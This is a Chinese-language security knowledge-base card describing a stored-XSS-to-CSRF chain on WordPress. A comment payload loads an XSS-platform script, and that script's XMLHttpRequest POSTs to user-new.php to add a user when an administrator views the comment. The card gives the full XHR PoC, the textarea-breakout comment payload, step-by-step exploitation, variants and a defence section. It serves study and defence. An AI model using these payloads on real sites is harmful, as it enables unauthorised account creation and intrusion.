---
id: web-generic-csrf-xss-platform-xhr-wordpress-comment-add-user
title: 存储型 XSS + XSS 平台 JS XHR 自动触发 CSRF：WordPress 评论注入 script，管理员查看时同源 XMLHttpRequest POST user-new.php 添加订阅者
type: scenario
domain: web
path: web/generic/csrf
technique: stored-xss-platform-xhr-auto-trigger-csrf-add-user
tags:
- web
- csrf
- xss
- stored-xss
- xss-platform
- xhr
- wordpress
- admin-user-add
- chain
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1493
  verified_at: '2026-12-22T00:16:41+08:00'
  notes: 已对照原文全文与20张本地截图核对：XSS 平台 csrf 项目 XHR 代码（POST user-new.php、Content-type 表单编码、body 含 _wpnonce_create-user=75ae076418、user_login=test2、email=test2@qq.com、role=subscriber、createuser=add）、评论载荷（/textarea 闭合与 script src 外链 http://localhost:8081/xsser/NcwIF7?1511330380）、页面源码中 &#8216;&#8221;&gt; 加 script 原样输出、用户列表新增 test2（全部4/管理员1/订阅者3）均与截图一致；卡内仅用泛指 XSS 平台与本地 URL，未写任何具体平台品牌或站点名；nonce 同会话边界已注明；未验证点：未在本地复现
url: /docs/web/generic/csrf/web-generic-csrf-xss-platform-xhr-wordpress-comment-add-user/
draft: false
kb_aliases:
- XSS 平台触发 CSRF
- 存储型 XSS 加 CSRF 添加用户
- XSS 平台 csrf 项目
- XMLHttpRequest POST 添加用户
- 评论区存储型 XSS 管理员触发
- 存储型XSS 自动发 CSRF 请求
---

## 一句话结论

站点存在存储型 XSS（WordPress 评论正文注入 `<script src=...>`）时，可在 XSS 平台写一段 XMLHttpRequest 代码，让它在管理员浏览器内以同源会话直接 POST `/wordpress/wp-admin/user-new.php`（`action=createuser`）添加订阅者用户；管理员只要打开含恶意评论的文章页，脚本就自动发出带 Cookie 的请求，用户列表里多出 test2。

## 原理

- **存储型 XSS 打到管理员**：作者以管理员账号在文章评论里提交 `</textarea>'"><script src=http://localhost:8081/xsser/NcwIF7?1511330380></script>`，页面源码的评论内容里原样出现 `<script src=http://localhost:8081/xsser/NcwIF7?1511330380></script>`（前面的引号被实体化为 `&#8216;&#8221;&gt;`）；评论持久化后，任何管理员打开该文章页面都会执行该脚本。
- **XSS 平台托管 JS**：在 XSS 平台建「csrf」项目，项目代码是一段 XMLHttpRequest：`xmlhttp.open("POST","http://localhost:8081/wordpress/wp-admin/user-new.php",true); xmlhttp.setRequestHeader("Content-type","application/x-www-form-urlencoded"); xmlhttp.send("action=createuser&_wpnonce_create-user=...&_wp_http_referer=/wordpress/wp-admin/user-new.php&user_login=test2&email=test2@qq.com&...&role=subscriber&createuser=add");`。平台给出可引用的脚本地址（`<script src=http://localhost:8081/xsser/NcwIF7?1511330380></script>`）。
- **为什么构成 CSRF**：脚本运行在 WordPress 源内（同源），浏览器会把管理员的 `wordpress_logged_in_*` Cookie 带在这条 XHR 上；`application/x-www-form-urlencoded` 属于简单请求、不触发 CORS 预检，同源发送更无限制；服务端按管理员会话处理，新增用户成功。
- **与手工表单 CSRF 的区别**：无需诱导管理员点「Submit request」——评论页加载即触发（原文「当管理员查看留言时就执行了我们的危险代码并发送了添加用户的请求」）。
- **边界**：原文 XHR 里的 `_wpnonce_create-user` 是作者从同一管理员会话抓到的值；WordPress nonce 与用户/会话绑定，若受害管理员会话不同需先取有效 nonce（原文未展开，例如先 GET 表单页再解析）。评论内容必须能让 `<script>` 存活（作者以管理员身份发评论；普通访客评论会被过滤）；目标若有 CSP/评论过滤需另行绕过。

## 触发条件

- 站点存在存储型 XSS（评论/留言等），且管理员会查看该内容。
- 被 CSRF 的目标接口只凭 Cookie 鉴权且同源可访问（如 WordPress `wp-admin/user-new.php`）。
- XSS 平台/外链脚本可达（或直接把攻击 JS 内联到 XSS payload 中）。
- 请求体为简单表单编码，无需预检；Cookie 未带 SameSite=Strict 等限制（同源请求不受跨站限制）。

## 利用步骤

1. 抓取正常添加用户请求，记录 URL 与 body 字段（`action=createuser`、`_wpnonce_create-user`、`_wp_http_referer`、`user_login`、`email`、`pass1`、`pass2`、`send_user_notification`、`role`、`createuser`）。
2. 在 XSS 平台新建项目（原文项目名 csrf），把 XHR 代码填进项目代码：POST 到 `http://<target>/wordpress/wp-admin/user-new.php`，`setRequestHeader("Content-type","application/x-www-form-urlencoded")`，`send(body)`（body 中 `user_login=test2`、`email=test2@qq.com`、`role=subscriber` 等）。
3. 取平台给出的引用脚本：`<script src=http://<xss平台>/xsser/<id>?<ts>></script>`。
4. 在 WordPress 评论框提交 `</textarea>'"><script src=http://.../xsser/NcwIF7?1511330380></script>` 并发表（原文为管理员登录后发评论）。
5. 管理员查看该文章/评论页 → 浏览器执行 script → XHR 带 Cookie POST → 用户列表新增 test2（原文图：全部(4)、管理员(1)、订阅者(3)：admin、test、test1、test2）。

## PoC

XSS 平台项目代码（按原文截图整理，等价结构）：

```javascript
var xmlhttp;
if (window.XMLHttpRequest) { xmlhttp = new XMLHttpRequest(); }
else { xmlhttp = new ActiveXObject("Microsoft.XMLHTTP"); }
xmlhttp.open("POST", "http://localhost:8081/wordpress/wp-admin/user-new.php", true);
xmlhttp.setRequestHeader("Content-type", "application/x-www-form-urlencoded");
xmlhttp.send("action=createuser&_wpnonce_create-user=75ae076418&_wp_http_referer=/wordpress/wp-admin/user-new.php&user_login=test2&email=test2%40qq.com&first_name=&last_name=&url=&pass1=...&pass2=...&send_user_notification=1&role=subscriber&createuser=add");
```

评论里的存储型 XSS 载荷（原文在 WordPress 评论框提交）：

```html
</textarea>'"><script src=http://localhost:8081/xsser/NcwIF7?1511330380></script>
```

## 变体与关联

- 关联：[[web-generic-csrf-missing-token-state-changing-endpoint]]（通用无 Token CSRF 自动提交）、[[web-generic-csrf-xss-same-origin-token-iframe-bypass]]（同源 XSS 读 token）、[[web-generic-csrf-ampache-localplay-no-token-name-stored-xss-admin-create]]、[[web-generic-csrf-cms-pseudo-xss-guestbook-img-sessionid-fixation-admin]]、[[web-generic-csrf-wordpress-user-new-burp-csrf-poc-generator-form]]（同篇的手工 Burp CSRF PoC 表单做法）。
- 变体：不依赖 XSS 平台时，可直接把 XHR/fetch 内联在 XSS payload 里；GET 型状态变更可用 `<img src=...>`；有 nonce 时脚本可先 GET 表单页解析 nonce 再 POST。
- 边界：原文 nonce 取自同一管理员会话，跨会话需重取；CSP、评论过滤、SameSite 会阻断。

## 检测与防御

- 评论/留言输出做 HTML 转义与白名单过滤（不允许 `<script>` 存活）；管理员查看不可信内容时避免直接渲染未过滤 HTML。
- 状态变更接口强制校验 CSRF Token/nonce 并校验 Origin/Referer；Cookie 设 SameSite=Lax/Strict（同源 XHR 仍会带 Cookie，故 SameSite 不防同源 XSS，只防跨站）。
- 检测：评论中出现 `<script`、`</textarea>`、`<img onerror` 等逃逸字符；管理员会话在打开某页面后立刻出现同源 `user-new.php` 等非预期 POST；XSS 平台/未知外链脚本域。
